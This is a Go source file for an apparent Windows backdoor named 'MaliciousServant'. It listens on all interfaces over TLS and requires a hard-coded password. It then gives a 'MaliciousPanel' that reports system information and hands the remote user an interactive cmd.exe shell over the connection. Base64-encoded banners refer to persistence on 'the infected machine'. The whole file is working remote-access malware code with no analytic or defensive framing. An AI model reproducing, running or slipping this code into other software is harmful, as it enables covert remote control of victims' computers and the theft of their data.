package main

import (
	"encoding/base64"
	"crypto/tls"
	"os/exec"
	"strings"
	"fmt"
	"net"
	"os"
)

func printGreetings(conn net.Conn){
	encodedHeader := "ICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgIAogIC9cXCwvXFwsICAgICAgICwsICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAtXy0vICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgLCAgCiAvfCB8fCB8fCAgICBfICAgfHwgICcgICAgICAgJyAgICAgICAgICAgICAgICAgICAgICAgICAgKF8gLyAgICAgICAgICAgICAgIDsgICAgICBfICAgICAgICAgIHx8ICAKIHx8IHx8IHx8ICAgPCBcLCB8fCBcXCAgXy1fIFxcICAvJ1xcIFxcIFxcICBfLV8sICAgICAgIChfIC0tXyAgIF8tXyAgLC5fLV8gXFwvXCAgPCBcLCBcXC9cXCA9fHw9IAogfHw9fD0gfHwgICAvLXx8IHx8IHx8IHx8ICAgfHwgfHwgfHwgfHwgfHwgfHxfLiAgICAgICAgICAtLV8gKSB8fCBcXCAgfHwgICB8fCB8ICAvLXx8IHx8IHx8ICB8fCAgCn58fCB8fCB8fCAgKCggfHwgfHwgfHwgfHwgICB8fCB8fCB8fCB8fCB8fCAgfiB8fCAgICAgICAgXy8gICkpIHx8LyAgICB8fCAgIHx8IHwgKCggfHwgfHwgfHwgIHx8ICAKIHwsIFxcLFxcLCAgXC9cXCBcXCBcXCBcXCwvIFxcIFxcLC8gIFxcL1xcICwtXy0gICAgICAgIChfLV8tICAgXFwsLyAgIFxcLCAgXFwvICAgXC9cXCBcXCBcXCAgXFwsIApfLSAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgCgpbK10gQXV0aG9yOiBrYXlsClsrXSBHaXRodWI6IGh0dHBzOi8vZ2l0aHViLmNvbS9rYXlsMjIKCgo="
	if header,err := base64.StdEncoding.DecodeString(encodedHeader); err != nil{
		conn.Write([]byte("[***] Welcome [***]\n\n"))
	} else{
		conn.Write(header)
	}
	conn.Write([]byte("[?] Type \"help\" to get a list of valid commands\n\n"))
	return
}

func printHelp(conn net.Conn){
	encodedPanel := "ICstKy0rICstKy0rLSstKyArLSstKy0rLSstKwogfE0gU3wgfEggZSBsIHB8IHxQIGEgbiBlIGx8CiArLSstKyArLSstKy0rLSsgKy0rLSstKy0rLSsKKy0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tKwp8Q29tbWFuZHM6CQkJCQkJCQl8CnwJCQkJCQkJCQl8CnwgaGVscAkJfCBQcmludCB0aGlzIGhlbHAgcGFuZWwJCQkJCXwKfCBzeXNpbmZvCXwgR2V0IHN5c3RlbSBpbmZvCQkJCQl8Cnwgc2hlbGwJCXwgU3Bhd24gYSBjbWQJCQkJCQl8CnwgZXhpdAkJfCBDbG9zZSB0Y3AgY29ubmVjdGlvbgkJCQkJfAp8IHJlbW92ZQl8IFJlbW92ZSBhbGwgcGVyc2lzdGVuY2UgZnJvbSB0aGUgaW5mZWN0ZWQgbWFjaGluZQl8CistLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLSsKCgo="
	helpPanel,err := base64.StdEncoding.DecodeString(encodedPanel)
	if err != nil{
		conn.Write([]byte("Commands: help | sysinfo | shell | exit | remove\n\n"))
	} else{
		conn.Write(helpPanel)
	}
	return
}

func printInfo(conn net.Conn){
	conn.Write([]byte(fmt.Sprintf("[***] SysInfo [***]\nHOSTNAME: %s\nUSER: %s\nOS: %s\nARCH: %s\nBINPATH: %s\n\n",hostname,execUser,sysOs,sysArch,binPath)))
	return
}

func getShell(conn net.Conn){
	cmd := exec.Command("cmd.exe")
	cmd.Stdin = conn
	cmd.Stdout = conn
	cmd.Stderr = conn
	cmd.Run()
	return
}

func confirmation(conn net.Conn) bool{
	resp := make([]byte,1024)
	conn.Write([]byte("[!] Are you sure you want to remove persistence? (Y/N)\n\n"))
	for {
		conn.Write([]byte("\nRESPONSE>> "))
		conn.Read(resp)
		switch strings.Split(string(resp),"\n")[0]{
		case "Y":
			conn.Write([]byte("[+] Starting persistence removal process...\n\n"))
			return true
		case "N":
			conn.Write([]byte("[+] Aborting persistence removal process...\n\n"))
			return false
		default:
			conn.Write([]byte("[!] Unknown response, please enter Y or N\n\n"))
		}
	}
}

func connHandler(conn net.Conn){
	defer conn.Close()
	resp := make([]byte,2048)

	// MaliciousServant passwd Auth (for passwd, check on main.go > svcPasswd var)
	conn.Read(resp)
	if strings.Split(string(resp),"\n")[0] == svcPasswd{
		printGreetings(conn)
		for {
			resp = make([]byte,2048)
			conn.Write([]byte("\nMaliciousPanel>> "))
			conn.Read(resp)
			switch strings.Split(string(resp),"\n")[0]{
			case "help":
				printHelp(conn)
			case "sysinfo":
				printInfo(conn)
			case "shell":
				conn.Write([]byte("[+] Handling cmd.exe over this tcp connection...\n"))
				getShell(conn)
			case "exit":
				conn.Write([]byte("[+] Closing connection...\n\n"))
				return
			case "remove":
				if confirmation(conn){
					removePersistence(conn)
				}
			default:
				conn.Write([]byte("[!] Unknown command, type \"help\" to get a list of valid commands\n\n"))
			}
		}
	}
	return	
}

func startBindShell(){
	cert,err := tls.X509KeyPair([]byte(certContent),[]byte(certKey))
	if err != nil{
		os.Exit(1)
	}
	tlsConfig := &tls.Config{
		Certificates: []tls.Certificate{cert},
	}
	listener,err := tls.Listen("tcp4","0.0.0.0:"+port,tlsConfig)
	if err != nil{
		os.Exit(1)
	}
	defer listener.Close()
	for {
		conn,err := listener.Accept()
		if err == nil{
			defer conn.Close()
			go connHandler(conn)
		}
	}
}
